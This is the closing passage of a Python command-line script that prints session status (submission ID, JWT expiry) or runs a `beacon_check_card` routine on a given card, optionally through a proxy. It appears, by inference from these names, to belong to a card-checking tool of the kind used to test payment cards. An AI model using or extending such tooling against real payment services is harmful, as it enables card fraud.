        print(f"[J] ✓ session OK: submission_id={s.submission_id}, jwt_exp={s.jwt_exp}")
        return

    if args.card:
        print(f"[J] checking {args.card} ...")
        r = await beacon_check_card(args.card, mgr, proxy=args.proxy)
        print(json.dumps(r, indent=2, ensure_ascii=False))
        return

    print("[J] use --build or --card")


if __name__ == "__main__":
    asyncio.run(_cli())
